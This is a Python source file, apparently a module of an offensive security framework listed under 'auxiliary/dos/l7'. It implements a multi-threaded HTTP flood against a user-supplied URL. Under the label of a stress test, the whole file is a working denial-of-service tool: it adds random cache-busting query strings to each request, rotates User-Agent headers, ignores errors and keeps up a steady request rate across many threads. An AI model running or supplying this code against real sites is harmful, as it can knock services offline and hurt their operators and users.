import random
import string
import threading
import time
import urllib.request

from ...module import Opt, module
from .common import user_agent


def _path():
    token = "".join(random.choices(string.ascii_lowercase + string.digits, k=8))
    return f"/?{token}={random.randint(1, 999999)}"


@module(
    path="auxiliary/dos/l7",
    name="Layer 7 Flood Stress Test",
    description="Send randomised HTTP requests at an application to stress-test Layer 7 handling.",
    options=[
        Opt("URL", "Target base URL", required=True),
        Opt("THREADS", "Number of request threads", type="int", default="64"),
        Opt("DURATION", "Duration in seconds", type="int", default="30"),
        Opt("RATE", "Requests per second per thread", type="int", default="20"),
    ],
)
def run(opts):
    base = opts["URL"].rstrip("/")
    threads = max(1, opts["THREADS"])
    duration = max(1, opts["DURATION"])
    rate = max(1, opts["RATE"])
    deadline = time.time() + duration
    counts = [0] * threads

    def worker(idx):
        sent = 0
        interval = 1.0 / rate
        while time.time() < deadline:
            url = base + _path()
            req = urllib.request.Request(url, headers={"User-Agent": user_agent()})
            try:
                urllib.request.urlopen(req, timeout=5).read(64)
            except Exception:
                pass
            sent += 1
            counts[idx] = sent
            time.sleep(interval)

    print(f"[*] l7 flood -> {base} for {duration}s, {threads} threads @ {rate}/s each")
    workers = [threading.Thread(target=worker, args=(i,), daemon=True) for i in range(threads)]
    start = time.time()
    for t in workers:
        t.start()
    try:
        while any(t.is_alive() for t in workers):
            time.sleep(0.5)
            print(f"\r[*] {sum(counts):,} requests  {time.time() - start:.0f}s", end="", flush=True)
    except KeyboardInterrupt:
        print("\n[!] interrupted")
    finally:
        for t in workers:
            t.join(timeout=1)
    print(f"\n[+] sent ~{sum(counts):,} requests in {time.time() - start:.1f}s")
    return 0
